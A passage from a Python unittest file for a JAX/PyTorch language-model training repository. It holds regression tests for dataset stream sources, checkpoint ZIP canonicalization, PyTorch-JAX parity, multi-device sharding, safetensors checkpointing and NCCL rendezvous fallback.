        with open(os.path.join(REPO_ROOT, "src", "elastic_window.py"), "r", encoding="utf-8") as f:
            ew_src = f.read()
        for own_repo in (
            "AjitKumar-Bio/DeepWeb",
            "AjitKumar-Bio/DeepCode",
            "AjitKumar-Bio/DeepMath",
            "AjitKumar-Bio/DeepSynth",
            "AjitKumar-Bio/DeepSFT",
        ):
            self.assertIn(own_repo, ew_src)
        # Ensure built-in streams (after _open_hf_stream) never invoke third-party/commercial datasets
        stream_body = ew_src[ew_src.index("def build_online_dataset_iterator("):]
        for commercial_call in (
            '_open_hf_stream("HuggingFaceFW/',
            '_open_hf_stream("HuggingFaceTB/',
            '_open_hf_stream("bigcode/',
            '_open_hf_stream("teknium/',
            '_open_hf_stream("openai/',
            '_open_hf_stream("ajibawa-2023/',
        ):
            self.assertNotIn(commercial_call, stream_body, f"Unexpected third-party stream call {commercial_call} in elastic_window.py")
        self.assertIn('if row.get("formatted_output")', ew_src)

    def test_23_eval_drift_canonical_tags_and_pt_zip_canonicalizer(self):
        """Verifies eval shares_drifted uses canonical domain tags (preventing mid-training HF re-fetches)
        and .pt ZIP canonicalization strips PyTorch LFH extra-field padding for libzip CHECKCONS compliance."""
        import struct
        import tempfile
        import zipfile
        from src.smart_mixture import map_domain_label_to_tag
        from src.cloud_sync import _canonicalize_pt_zip

        # 1. All 5 Deep dataset eval display names map to their canonical curriculum keys
        self.assertEqual(map_domain_label_to_tag("Educational & Academic (AjitKumar-Bio/DeepWeb)"), "edu_academic")
        self.assertEqual(map_domain_label_to_tag("Code Repositories (AjitKumar-Bio/DeepCode)"), "code")
        self.assertEqual(map_domain_label_to_tag("Mathematics & Proofs (AjitKumar-Bio/DeepMath)"), "math")
        self.assertEqual(map_domain_label_to_tag("Synthetic Textbooks (AjitKumar-Bio/DeepSynth)"), "cosmopedia")
        self.assertEqual(map_domain_label_to_tag("Broad Web (AjitKumar-Bio/DeepWeb)"), "broad_web")

        # 2. train_v5_tpu_jax.py normalizes eval_domains via map_domain_label_to_tag when checking shares_drifted
        with open(os.path.join(REPO_ROOT, "training", "train_v5_tpu_jax.py"), "r", encoding="utf-8") as f:
            tpu_src = f.read()
        self.assertIn("active_shares.get(map_domain_label_to_tag(d)", tpu_src)

        # 3. Synthesize a PyTorch-like ZIP with LFH 'FB' extra padding (omitted in CDH) and verify canonicalization
        with tempfile.TemporaryDirectory() as td:
            pt_path = os.path.join(td, "v5_micro_latest.pt")
            payload_a = b"\x80\x02}q\x00."
            payload_b = bytes(range(256)) * 8
            with zipfile.ZipFile(pt_path, "w", compression=zipfile.ZIP_STORED) as zf:
                zi_a = zipfile.ZipInfo("archive/data.pkl")
                zi_a.extra = b"FB\x08\x00" + b"\x00" * 8
                zf.writestr(zi_a, payload_a)
                zi_b = zipfile.ZipInfo("archive/data/0")
                zi_b.extra = b"FB\x10\x00" + b"\x00" * 16
                zf.writestr(zi_b, payload_b)

            self.assertTrue(_canonicalize_pt_zip(pt_path))
            # Verify strict zero-extra-field, flag_bits=0, contiguous LFH==CDH layout and identical payloads
            with zipfile.ZipFile(pt_path, "r") as zf:
                infos = zf.infolist()
                self.assertEqual([i.filename for i in infos], ["archive/data.pkl", "archive/data/0"])
                self.assertEqual(zf.read("archive/data.pkl"), payload_a)
                self.assertEqual(zf.read("archive/data/0"), payload_b)
                expected_off = 0
                with open(pt_path, "rb") as fh:
                    for info in infos:
                        self.assertEqual(info.extra, b"")
                        self.assertEqual(info.flag_bits & 0x08, 0)
                        self.assertEqual(info.header_offset, expected_off)
                        fh.seek(info.header_offset)
                        sig, _, flag, _, _, _, crc, csz, usz, fn_len, ex_len = struct.unpack("<4sHHHHHIIIHH", fh.read(30))
                        self.assertEqual(sig, b"PK\x03\x04")
                        self.assertEqual(flag & 0x08, 0)
                        self.assertEqual(ex_len, 0)
                        self.assertEqual(crc, info.CRC)
                        self.assertEqual(csz, info.compress_size)
                        self.assertEqual(usz, info.file_size)
                        expected_off = info.header_offset + 30 + fn_len + csz

            # Idempotent on already-canonical zip, and returns False on corrupted file
            self.assertTrue(_canonicalize_pt_zip(pt_path))
            bad_path = os.path.join(td, "corrupt.pt")
            with open(bad_path, "wb") as bf:
                bf.write(b"PK\x03\x04truncated")
            self.assertFalse(_canonicalize_pt_zip(bad_path))

        # 4. sync.php retains ZipArchive::CHECKCONS and falls back safely on ER_INCONS
        with open(os.path.join(REPO_ROOT, "deploy", "bioflo", "sync.php"), "r", encoding="utf-8") as f:
            php_src = f.read()
        self.assertIn("ZipArchive::CHECKCONS", php_src)
        self.assertIn("ZipArchive::ER_INCONS", php_src)
        self.assertIn("ZipArchive::RDONLY", php_src)

    def test_24_pytorch_jax_full_parity_invariants(self):
        """Regression test for complete PyTorch <-> JAX architectural, numerical, and checkpoint parity."""
        with open(os.path.join(REPO_ROOT, "src", "pytorch", "spheroid_v5.py"), "r", encoding="utf-8") as f:
            pt_src = f.read()
        with open(os.path.join(REPO_ROOT, "src", "jax", "checkpoint.py"), "r", encoding="utf-8") as f:
            ckpt_src = f.read()

        # 1. Dead motor_decoder.plan_init removed; efference_gate & efference_proj gated on use_per_token_efference
        self.assertNotIn("self.plan_init =", pt_src)
        self.assertIn("self.efference_gate = nn.Linear(surface_dim, surface_dim, bias=False) if use_per_token_efference else None", pt_src)
        self.assertIn("self.efference_proj = nn.Linear(surface_dim, surface_dim, bias=False) if use_per_token_efference else None", pt_src)
        self.assertIn('use_per_token_efference=getattr(self.config, "use_per_token_efference", False)', pt_src)
        self.assertIn('use_parallel_plan_scan=getattr(self.config, "use_parallel_plan_scan", False)', pt_src)

        # 2. step_efference_fast depth-decay gamma schedule mirrors JAX emit_step
        self.assertIn("decay_rate = math.exp(math.log(gamma_end / gamma_0) / float(max(K - 2, 1)))", pt_src)
        self.assertIn("gamma_vals = [gamma_0 * (decay_rate ** k) for k in range(K - 1)] + [0.0]", pt_src)
        self.assertIn("gamma_vals[15] = 0.0", pt_src)

        # 3. Parallel plan scan parity in BOTH single-step forward() and sequence Hillis-Steele scan
        self.assertIn('use_par_plan = bool(getattr(self, "use_parallel_plan_scan", False)) and not bool(getattr(self, "use_per_token_efference", False))', pt_src)
        self.assertIn("h = self.norm_mid(h_pre + gate[4] * plan) if use_par_plan else h_pre", pt_src)
        self.assertIn("b_seq = torch.cat([b_seq[:, :1, :] + (pd * cur_plan.float()).unsqueeze(1), b_seq[:, 1:, :]], dim=1)", pt_src)

        # 4. Tri-head per-token affine parity (affine_scale * affine_{think,act,answer}) in forward, forward_sequence, emit_tri_head_logits, generate, and generate_causal_prefill
        self.assertIn("per_token_affine: Optional[torch.Tensor] = None", pt_src)
        self.assertIn("affine_scale_override: Optional[torch.Tensor] = None", pt_src)
        self.assertIn("aff_th = self.affine_scale * self.affine_think if self.affine_think is not None else self.affine_scale", pt_src)
        self.assertIn("aff_ac = self.affine_scale * self.affine_act if self.affine_act is not None else self.affine_scale", pt_src)
        self.assertIn("aff_an = self.affine_scale * self.affine_answer if self.affine_answer is not None else self.affine_scale", pt_src)
        self.assertIn("per_token_affine=per_token_affine", pt_src)
        # Missing legacy tri-head modulators default to identity (ones_like), never squaring affine_scale
        self.assertIn("mapped[tri_k] = torch.ones_like(base_affine)", pt_src)
        self.assertIn("adapted[tri_k] = torch.ones_like(base_affine)", pt_src)
        self.assertIn("target_params[tri_k] = jnp.ones_like(base_affine)", ckpt_src)

        # 5. PyTorch generate() uses causal fb_history sensory self-attention, prompt_pos_offset, and use_sensory_core_coupling
        self.assertIn("fb_history: Optional[torch.Tensor] = None", pt_src)
        self.assertIn('use_core_coupling = bool(getattr(self.config, "use_sensory_core_coupling", False))', pt_src)
        self.assertIn("pos_offset=prompt_pos_offset", pt_src)
        self.assertIn("theta=self.rope_theta", pt_src)

        # 6. Bidirectional checkpoint key mappings (JAX <-> PyTorch) for sync_inward_phi, perceptual, and MTP heads
        self.assertIn('if k.startswith("core.sync_inward_phi.") and t.ndim == 3:', pt_src)
        self.assertIn('"perceptual.norm_in.weight": "perceptual_projector.0.weight"', pt_src)
        self.assertIn('if k.startswith("motor.mtp."):', pt_src)
        self.assertIn('if target_k.startswith("mtp_heads."):', ckpt_src)
        self.assertIn('("sensory.extra_layers.", "sensory_dnn.extra_layers.")', ckpt_src)

    def test_25_multi_tpu_spmd_sharding_and_fast_inference(self):
        """Regression test for 2D Multi-TPU SPMD model splitting, masked FlashAttention, and O(1) KV decode."""
        import importlib.util
        sharding_path = os.path.join(REPO_ROOT, "src", "jax", "sharding.py")
        spec = importlib.util.spec_from_file_location("v5_sharding_mod", sharding_path)
        sharding_mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(sharding_mod)

        from src.v5_config import ModelConfigV5, PRESETS_V5

        # 1. resolve_valid_mp_size: respects head divisibility, vocab divisibility, and device count
        cfg_micro = ModelConfigV5(**PRESETS_V5["v5_micro"])    # num_heads=6, surface_dim=384
        cfg_base = ModelConfigV5(**PRESETS_V5["v5_base"])      # num_heads=16, surface_dim=1024
        self.assertEqual(sharding_mod.resolve_valid_mp_size(8, requested_mp_size=1, config=cfg_micro), 1)
        self.assertEqual(sharding_mod.resolve_valid_mp_size(8, requested_mp_size=2, config=cfg_micro), 2)
        self.assertEqual(sharding_mod.resolve_valid_mp_size(8, requested_mp_size=4, config=cfg_micro), 2)  # 6 heads not div by 4 -> falls back to 2
        self.assertEqual(sharding_mod.resolve_valid_mp_size(8, requested_mp_size=4, config=cfg_base), 4)
        self.assertEqual(sharding_mod.resolve_valid_mp_size(1, requested_mp_size=4, config=cfg_base), 1)

        # 2. 2D ("fsdp", "mp") partition rules for Megatron-style column/row + 3D shell SwiGLU + 32K vocab
        # Mesh (fsdp=4, mp=2)
        self.assertEqual(sharding_mod.get_param_partition_tuple("sensory.embedding.weight", (32768, 1024), 4, 2), ("mp", "fsdp"))
        self.assertEqual(sharding_mod.get_param_partition_tuple("motor.head.weight", (32768, 1024), 4, 2), ("mp", "fsdp"))
        self.assertEqual(sharding_mod.get_param_partition_tuple("sensory.q_proj.weight", (1024, 1024), 4, 2), ("mp", "fsdp"))
        self.assertEqual(sharding_mod.get_param_partition_tuple("sensory.out_proj.weight", (1024, 1024), 4, 2), ("fsdp", "mp"))
        self.assertEqual(sharding_mod.get_param_partition_tuple("core.intra_swiglu.w_gate", (12, 1024, 2048), 4, 2), ("fsdp", None, "mp"))
        self.assertEqual(sharding_mod.get_param_partition_tuple("core.intra_swiglu.w_down", (12, 2048, 1024), 4, 2), ("fsdp", "mp", None))
        self.assertEqual(sharding_mod.get_param_partition_tuple("motor.fc_gate.weight", (2048, 1024), 4, 2), ("mp", "fsdp"))
        self.assertEqual(sharding_mod.get_param_partition_tuple("motor.fc_down.weight", (1024, 2048), 4, 2), ("fsdp", "mp"))
        # 1D norms/biases stay replicated (no wasted collective traffic)
        self.assertEqual(sharding_mod.get_param_partition_tuple("motor.norm_out.weight", (1024,), 4, 2), (None,))
        # Indivisible K=5 falls back cleanly to sharding D on fsdp and 2D on mp (never raises ValueError)
        self.assertEqual(sharding_mod.get_param_partition_tuple("core.intra_swiglu.w_gate", (5, 384, 512), 4, 2), (None, "fsdp", "mp"))
        self.assertEqual(sharding_mod.get_param_partition_tuple("core.gate_weight", (3, 7), 4, 2), (None, None))

        # 3. Memory sharding math & auto-SPMD HBM heuristic
        class _FakeMesh:
            shape = {"fsdp": 4, "mp": 2}
        sample_shapes = {
            "sensory.embedding.weight": (32768, 1536),
            "sensory.q_proj.weight": (1536, 1536),
            "core.intra_swiglu.w_gate": (16, 1536, 3072),
            "core.intra_swiglu.w_down": (16, 3072, 1536),
            "motor.norm_out.weight": (1536,),
        }
        mem = sharding_mod.estimate_sharded_memory_summary(sample_shapes, mesh=_FakeMesh())
        self.assertEqual(mem["total_devices"], 8.0)
        self.assertLess(mem["per_device_mb"], mem["total_mb"] / 7.5)  # ~8x HBM reduction across 8 TPUs
        use_micro, mp_micro = sharding_mod.should_auto_use_spmd(40_700_000, num_devices=8, device_hbm_gb=16.0)
        self.assertFalse(use_micro)
        self.assertEqual(mp_micro, 1)
        use_1_5b, mp_1_5b = sharding_mod.should_auto_use_spmd(1_500_000_000, num_devices=8, device_hbm_gb=16.0)
        self.assertTrue(use_1_5b)
        self.assertGreaterEqual(mp_1_5b, 2)
        use_1dev, _ = sharding_mod.should_auto_use_spmd(1_500_000_000, num_devices=1, device_hbm_gb=16.0)
        self.assertFalse(use_1dev)

        # 4. Source invariants in v5_model.py, spheroid_optimizer.py, and train_v5_tpu_jax.py
        with open(os.path.join(REPO_ROOT, "src", "jax", "v5_model.py"), "r", encoding="utf-8") as f:
            v5_src = f.read()
        with open(os.path.join(REPO_ROOT, "src", "jax", "spheroid_optimizer.py"), "r", encoding="utf-8") as f:
            opt_src = f.read()
        with open(os.path.join(REPO_ROOT, "training", "train_v5_tpu_jax.py"), "r", encoding="utf-8") as f:
            tpu_src = f.read()

        # Masked & offset-causal XLA FlashAttention fast path enabled
        self.assertIn("_DPA_SUPPORTS_MASK", v5_src)
        self.assertIn('dpa_kwargs["mask"] = attn_mask.astype(jnp.bool_)', v5_src)
        self.assertIn("mask=comb_mask", v5_src)
        # O(1) pre-rotated unified KV cache (no per-step concat or O(L) RoPE recomputation in decode)
        self.assertIn("keys_pre_rotated: bool = False", v5_src)
        self.assertIn("keys_pre_rotated=True", v5_src)
        self.assertIn("nxt_full_k = lax.dynamic_update_slice(full_k_buf, new_k_rot, (0, 0, kv_write_pos, 0))", v5_src)
        self.assertNotIn("full_k = jnp.concatenate([prompt_k, k_buf], axis=2)", v5_src)
        # JIT-traceable temperature & pre-JIT bucketed fast inference builder
        self.assertIn("def build_fast_generate_fn(", v5_src)
        self.assertIn("jnp.where(temp_f > 1e-4, sampled_tok, greedy_tok)", v5_src)
        # 2D SPMD trainer & eval engine with buffer donation and fused microbatch scan
        self.assertIn("def build_spmd_train_step_spheroid(", opt_src)
        self.assertIn("def build_spmd_eval_step(", opt_src)
        self.assertIn("donate_argnums = (0, 1) if allow_donate else ()", opt_src)
        self.assertIn("donate_argnums=donate_argnums", opt_src)
        # CLI flags & SPMD wiring in train_v5_tpu_jax.py
        self.assertIn('choices=["auto", "local_sgd", "fsdp", "spmd", "single"]', tpu_src)
        self.assertIn('"--mp_size"', tpu_src)
        self.assertIn("unshard_to_host(", tpu_src)
        self.assertIn("prefetch=not (use_multi_tpu_local_sgd or use_multi_tpu_spmd)", tpu_src)

    def test_26_jax_native_safetensors_compressed_cloud_and_eval_invariants(self):
        """Regression test for JAX-native Safetensors checkpointing, lossless BF16 byte-shuffle
        cloud upload compression, pure-JAX eval/benchmark/test scripts, and PyTorch export bridge.
        """
        import importlib.util
        import json
        import random
        import struct
        import tempfile
        import zipfile
        import zlib

        # Load src.jax.checkpoint as a package module so relative imports resolve
        ckpt_path_mod = os.path.join(REPO_ROOT, "src", "jax", "checkpoint.py")
        import src.jax.checkpoint as ckpt_mod

        # 1. Lossless BF16 byte-plane shuffle: exact round-trip & strong upload compression gain
        rng = random.Random(2026)
        raw_bf16_parts = [struct.pack("<f", rng.gauss(0.0, 0.02))[2:] for _ in range(100_000)]
        raw_bf16 = b"".join(raw_bf16_parts)  # 200 KB of realistic Gaussian neural-weight BF16 bytes
        shuffled = ckpt_mod._byte_shuffle_bf16(raw_bf16)
        restored = ckpt_mod._byte_unshuffle_bf16(shuffled)
        self.assertEqual(restored, raw_bf16, "BF16 byte-plane shuffle must be 100% lossless bit-for-bit")

        unshuffled_zip = zlib.compress(raw_bf16, level=6)
        shuffled_zip = zlib.compress(shuffled, level=6)
        self.assertLess(
            len(shuffled_zip),
            int(len(raw_bf16) * 0.72),
            f"Shuffled BF16 DEFLATE must shrink raw BF16 upload by >28% (got {len(shuffled_zip)} vs {len(raw_bf16)})",
        )
        self.assertLess(
            len(shuffled_zip),
            int(len(unshuffled_zip) * 0.92),
            f"Byte-plane shuffle must materially outperform unshuffled DEFLATE ({len(shuffled_zip)} vs {len(unshuffled_zip)})",
        )

        # 2. Format detectors, sidecar path helpers, and discover_latest_checkpoint (.safetensors priority)
        with tempfile.TemporaryDirectory() as tmpdir:
            # Valid minimal safetensors file
            hdr_bytes = json.dumps({"w": {"dtype": "BF16", "shape": [2], "data_offsets": [0, 4]}}).encode("utf-8")
            st_file = os.path.join(tmpdir, "v5_micro_step_1000.safetensors")
            with open(st_file, "wb") as f:
                f.write(struct.pack("<Q", len(hdr_bytes)) + hdr_bytes + b"\x00\x3f\x00\x3f")

            # Valid .safetensors.zip cloud bundle
            zip_file = os.path.join(tmpdir, "v5_micro_cloud.safetensors.zip")
            with zipfile.ZipFile(zip_file, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                zf.writestr("manifest.json", json.dumps({"format": "cerebro_v5_safetensors_zip", "byte_shuffle": "bf16_v1"}))
                zf.writestr("model.safetensors.bshuf", b"\x00\x00\x3f\x3f")

            # Competing legacy .pt at identical step 1000
            pt_file = os.path.join(tmpdir, "v5_micro_step_1000.pt")
            with open(pt_file, "wb") as f:
                f.write(b"PK\x03\x04dummy")

            self.assertTrue(ckpt_mod.is_safetensors_file(st_file))
            self.assertFalse(ckpt_mod.is_safetensors_file(zip_file))
            self.assertTrue(ckpt_mod.is_safetensors_zip_bundle(zip_file))
            self.assertTrue(zipfile.is_zipfile(zip_file))
            self.assertEqual(ckpt_mod._sidecar_json_path(st_file), os.path.join(tmpdir, "v5_micro_step_1000.json"))
            self.assertEqual(ckpt_mod._opt_safetensors_path(st_file), os.path.join(tmpdir, "v5_micro_step_1000.opt.safetensors"))

            # Prefer .safetensors over .pt at identical step 1000
            picked_path, picked_step, _ = ckpt_mod.discover_latest_checkpoint(tmpdir)
            self.assertEqual(picked_path, st_file)
            self.assertEqual(picked_step, 1000)

        # 3. JAX-native eval/benchmark/chat/test scripts have zero hard top-level `import torch`
        jax_native_scripts = [
            os.path.join(REPO_ROOT, "training", "train_v5_sft.py"),
            os.path.join(REPO_ROOT, "scripts", "generate_sample_live.py"),
            os.path.join(REPO_ROOT, "scripts", "eval_passkey_retrieval.py"),
            os.path.join(REPO_ROOT, "scripts", "chat_cerebro_v5.py"),
            os.path.join(REPO_ROOT, "scripts", "benchmark_industry_standard.py"),
            os.path.join(REPO_ROOT, "scripts", "benchmark_frontier_suite.py"),
            os.path.join(REPO_ROOT, "scripts", "benchmark_cerebro_cognitive.py"),
        ]
        for script_path in jax_native_scripts:
            with open(script_path, "r", encoding="utf-8") as f:
                src = f.read()
            self.assertNotIn("\nimport torch\n", src, f"{os.path.basename(script_path)} must not hard-import torch")
            self.assertNotIn("\nimport torch.nn", src, f"{os.path.basename(script_path)} must not hard-import torch.nn")

        # Architecture test is JAX-native with torch strictly optional
        with open(os.path.join(REPO_ROOT, "training", "test_v5_architecture.py"), "r", encoding="utf-8") as f:
            arch_test_src = f.read()
        self.assertIn("class TestCerebroSpheroidV5JAX", arch_test_src)
        self.assertIn("@unittest.skipUnless(HAS_TORCH", arch_test_src)
        self.assertIn("save_jax_cloud_bundle", arch_test_src)

        # Trainers switched to Safetensors + compressed cloud bundles
        with open(os.path.join(REPO_ROOT, "training", "train_v5_tpu_jax.py"), "r", encoding="utf-8") as f:
            tpu_src = f.read()
        self.assertIn("save_jax_safetensors", tpu_src)
        self.assertIn("save_jax_cloud_bundle", tpu_src)
        self.assertIn(".safetensors", tpu_src)

        with open(os.path.join(REPO_ROOT, "training", "train_v5_sft.py"), "r", encoding="utf-8") as f:
            sft_src = f.read()
        self.assertIn("AsyncCheckpointManager", sft_src)
        self.assertIn("load_raw_checkpoint_dict", sft_src)
        self.assertIn(".safetensors", sft_src)

        with open(ckpt_path_mod, "r", encoding="utf-8") as f:
            ckpt_src = f.read()
        self.assertIn("def save_jax_cloud_bundle(", ckpt_src)
        self.assertIn("ZIP_DEFLATED", ckpt_src)

        # PyTorch compatibility & export bridge exists and supports loading Safetensors directly
        self.assertTrue(os.path.exists(os.path.join(REPO_ROOT, "scripts", "export_jax_to_pytorch.py")))
        with open(os.path.join(REPO_ROOT, "src", "pytorch", "spheroid_v5.py"), "r", encoding="utf-8") as f:
            pt_src = f.read()
        self.assertIn("load_raw_checkpoint_dict", pt_src)

        # Requirements include safetensors and do not force torch installation
        with open(os.path.join(REPO_ROOT, "requirements.txt"), "r", encoding="utf-8") as f:
            req_src = f.read()
        self.assertIn("safetensors", req_src)
        self.assertNotIn("\ntorch>=2.0.0\n", req_src)

    def test_27_autotuner_remat_respect_and_multi_gpu_spmd_invariants(self):
        """Regression test for T4/multi-GPU OOM & NCCL rendezvous fixes:
        1) AutoTuner remat=True is honored unless --remat false was explicitly passed;
        2) AutoTuner clears single-device VRAM/HBM caches after tuning;
        3) Multi-GPU auto mode selects single-controller FSDP SPMD over pmap Local-SGD;
        4) Batch scaling divides eff_target by spmd_fsdp_size before computing grad_accum.
        """
        import importlib.util

        sharding_path = os.path.join(REPO_ROOT, "src", "jax", "sharding.py")
        spec = importlib.util.spec_from_file_location("v5_sharding_gpu_unit", sharding_path)
        sharding_mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(sharding_mod)

        # 1. Multi-GPU (e.g. 2x Tesla T4 with v5_micro) automatically prefers FSDP SPMD; TPU behavior unchanged
        use_gpu_spmd, gpu_mp = sharding_mod.should_auto_use_spmd(40_699_228, num_devices=2, device_hbm_gb=10.9, backend="GPU")
        self.assertTrue(use_gpu_spmd)
        self.assertEqual(gpu_mp, 1)
        use_tpu_spmd, tpu_mp = sharding_mod.should_auto_use_spmd(40_699_228, num_devices=8, device_hbm_gb=16.0, backend="TPU")
        self.assertFalse(use_tpu_spmd)
        self.assertEqual(tpu_mp, 1)

        # 2. Check trainer invariants (parsing remat_explicit from raw_args, honoring AutoTuner remat, clearing cache, SPMD batch scaling)
        with open(os.path.join(REPO_ROOT, "training", "train_v5_tpu_jax.py"), "r", encoding="utf-8") as f:
            tpu_src = f.read()
        with open(os.path.join(REPO_ROOT, "training", "train_v5_sft.py"), "r", encoding="utf-8") as f:
            sft_src = f.read()
        with open(os.path.join(REPO_ROOT, "autotune", "engine.py"), "r", encoding="utf-8") as f:
            engine_src = f.read()

        # parse_args / parse_sft_args inspect raw_args rather than crashing on args_list=None
        self.assertIn("for arg in raw_args", tpu_src)
        self.assertNotIn("for arg in args_list", tpu_src)
        self.assertIn("parsed.remat_explicit", tpu_src)
        self.assertIn("parsed.remat_explicit", sft_src)

        # Non-explicit --remat honors AutoTuner remat=True in both trainers while keeping test_21 defaults
        self.assertIn('elif not getattr(args, "remat_explicit", False) and bool(best_cfg.get("remat", False)):', tpu_src)
        self.assertIn('elif not getattr(args, "remat_explicit", False) and bool(best_cfg.get("remat", False)):', sft_src)

        # AutoTuner cache clearing runs after tuning
        self.assertIn("clear_v5_adapter_cache()", engine_src)
        self.assertIn("clear_v5_adapter_cache()", tpu_src)
        self.assertIn("clear_v5_adapter_cache()", sft_src)

        # NCCL async error handling, dual-T4 P2P/IB guard, GPU backend passed to should_auto_use_spmd, and SPMD-aware grad_accum scaling
        self.assertIn('os.environ.setdefault("NCCL_ASYNC_ERROR_HANDLING", "1")', tpu_src)
        self.assertIn('os.environ.setdefault("NCCL_P2P_DISABLE", "1")', tpu_src)
        self.assertIn("backend=backend", tpu_src)
        self.assertIn("args.grad_accum = max(1, eff_target // max(1, args.batch_size * spmd_dp))", tpu_src)
        self.assertIn("eff_batch_size = args.batch_size * spmd_dp * getattr(args, \"grad_accum\", 1)", tpu_src)
        self.assertIn('_pmap_prefetch_device_put = ("TPU" in backend)', tpu_src)
        # Topology is resolved BEFORE Step 7 batch scaling
        self.assertLess(
            tpu_src.index("use_multi_tpu_spmd = ("),
            tpu_src.index("# 7. Effective Batch Size & Target Token Budget Scheduling"),
        )

    def test_28_hardware_benchmark_and_multidevice_rendezvous_invariants(self):
        """Regression test for:
        1) Dedicated JAX hardware utilization & step latency benchmarker (`src/jax/hardware_benchmark.py`);
        2) Multi-device NCCL/XLA rendezvous coordinator & clique recovery (`src/jax/rendezvous.py`);
        3) Trainer integration in `train_v5_tpu_jax.py` avoiding dual-T4 `Acquire clique` stalls.
        """
        import importlib.util
        import json
        import types
        from unittest import mock

        # 1. Load hardware_benchmark directly (works stdlib-only without requiring jax/torch locally)
        hb_path = os.path.join(REPO_ROOT, "src", "jax", "hardware_benchmark.py")
        hb_spec = importlib.util.spec_from_file_location("v5_hw_bench_unit", hb_path)
        hb_mod = importlib.util.module_from_spec(hb_spec)
        hb_spec.loader.exec_module(hb_mod)

        micro_cfg = hb_mod.resolve_preset_config("v5_micro")
        p_info = hb_mod.estimate_v5_parameter_breakdown(micro_cfg)
        self.assertGreater(p_info["total_params"], 35_000_000)
        self.assertLess(p_info["total_params"], 50_000_000)

        flops_no_remat = hb_mod.estimate_v5_step_flops(micro_cfg, batch_size=4, seq_len=2048, remat=False, num_devices=2)
        flops_remat = hb_mod.estimate_v5_step_flops(micro_cfg, batch_size=4, seq_len=2048, remat=True, num_devices=2)
        self.assertGreater(flops_remat["total_step_flops"], flops_no_remat["total_step_flops"])
        self.assertAlmostEqual(flops_remat["remat_recompute_factor"], 1.33, places=2)

        t4_prof = hb_mod.profile_v5_workload(
            preset="v5_micro",
            hardware="tesla_t4",
            batch_size=4,
            seq_len=2048,
            remat=True,
            dtype="float32",
            num_devices=2,
            execution_mode="spmd",
            measured_step_ms=1581.0,
            measured_vram_gb=3.1,
            rendezvous_ms=14.2,
        )
        self.assertEqual(t4_prof["hardware_id"], "tesla_t4")
        self.assertEqual(t4_prof["vram_used_gb"], 3.1)
        self.assertGreater(t4_prof["compute_utilization_pct"], 0.0)
        self.assertLessEqual(t4_prof["compute_utilization_pct"], 100.0)
        self.assertGreater(t4_prof["latency_breakdown_ms"]["remat_recompute_ms"], 0.0)
        self.assertGreater(t4_prof["latency_breakdown_ms"]["collective_sync_ms"], 0.0)
        self.assertEqual(t4_prof["rendezvous_ms"], 14.2)

        dash_payload = hb_mod.build_dashboard_hardware_telemetry(
            REPO_ROOT, preset="v5_micro", hardware="tesla_t4", num_devices=2, seq_len=2048, dtype="float32"
        )
        self.assertIn("analytical_sweep", dash_payload)
        self.assertEqual(len(dash_payload["analytical_sweep"]), 10)
        self.assertIn("recorded_configs", dash_payload)
        self.assertGreater(len(dash_payload["recorded_configs"]), 0)
        # Ensure JSON-serializable cleanly
        json.dumps(dash_payload)

        # 2. Load rendezvous directly & verify NCCL env detection + retry/single-device fallback
        rdv_path = os.path.join(REPO_ROOT, "src", "jax", "rendezvous.py")
        rdv_spec = importlib.util.spec_from_file_location("v5_rendezvous_unit", rdv_path)
        rdv_mod = importlib.util.module_from_spec(rdv_spec)
        rdv_spec.loader.exec_module(rdv_mod)

        clique_err = RuntimeError(
            "E1205 13:20:43.607427 181 rendezvous.cc:116] Acquire clique: devices=2:[0,1]; "
            "local_participants=2; Expected 2 threads to join the rendezvous, but not all of them arrived on time."
        )
        self.assertTrue(rdv_mod.is_rendezvous_error(clique_err))
        self.assertFalse(rdv_mod.is_rendezvous_error(ValueError("unrelated shape mismatch")))

        with mock.patch.dict(os.environ, {}, clear=True):
            with mock.patch.object(
                rdv_mod,
                "_detect_gpu_topology",
                return_value={
                    "has_nvidia_smi": True,
                    "gpu_count": 2,
                    "gpu_names": ["GPU 0: Tesla T4", "GPU 1: Tesla T4"],
                    "has_nvlink": False,
                    "is_pcie_t4_cluster": True,
                },
            ), mock.patch.object(rdv_mod, "_get_shm_mb", return_value=64.0):
                applied = rdv_mod.configure_multidevice_nccl_env(verbose=False)
            self.assertEqual(os.environ.get("NCCL_ASYNC_ERROR_HANDLING"), "1")
            self.assertEqual(os.environ.get("NCCL_P2P_DISABLE"), "1")
            self.assertEqual(os.environ.get("NCCL_IB_DISABLE"), "1")
            self.assertEqual(os.environ.get("NCCL_SHM_DISABLE"), "1")
            self.assertTrue(applied.get("pcie_p2p_disabled"))

        fake_jax = types.SimpleNamespace(clear_caches=lambda: None)
        fake_devs = ["cuda:0", "cuda:1"]

        # Retry succeeds on 2nd attempt
        calls = {"n": 0}
        def _flaky_barrier(*_args, **_kwargs):
            calls["n"] += 1
            if calls["n"] == 1:
                raise clique_err
            return 12.5

        with mock.patch.dict("sys.modules", {"jax": fake_jax}), \
             mock.patch.object(rdv_mod, "run_device_rendezvous_barrier", side_effect=_flaky_barrier), \
             mock.patch("time.sleep", return_value=None):
            res_ok = rdv_mod.acquire_multidevice_clique_or_fallback(
                fake_devs, requested_mode="spmd", max_retries=3, retry_delay_sec=0.01, verbose=False
            )
        self.assertTrue(res_ok["ok"])
        self.assertFalse(res_ok["fallback_to_single"])
        self.assertEqual(res_ok["attempts"], 2)
        self.assertEqual(len(res_ok["active_devices"]), 2)

        # Persistent failure degrades cleanly to single device
        with mock.patch.dict("sys.modules", {"jax": fake_jax}), \
             mock.patch.object(rdv_mod, "run_device_rendezvous_barrier", side_effect=clique_err), \
             mock.patch("time.sleep", return_value=None):
            res_fb = rdv_mod.acquire_multidevice_clique_or_fallback(
                fake_devs, requested_mode="spmd", max_retries=2, retry_delay_sec=0.01, verbose=False
            )
        self.assertTrue(res_fb["ok"])
        self.assertTrue(res_fb["fallback_to_single"])
        self.assertEqual(res_fb["mode"], "single")
        self.assertEqual(res_fb["active_devices"], ["cuda:0"])

        # 3. Verify train_v5_tpu_jax.py loads rendezvous pre-JAX, acquires clique before streaming, and logs hardware telemetry
        with open(os.path.join(REPO_ROOT, "training", "train_v5_tpu_jax.py"), "r", encoding="utf-8") as f:
            tpu_src = f.read()
        self.assertIn("configure_multidevice_nccl_env", tpu_src)
        self.assertIn("maybe_initialize_distributed", tpu_src)
        self.assertIn("acquire_multidevice_clique_or_fallback", tpu_src)
        self.assertIn("is_rendezvous_error", tpu_src)
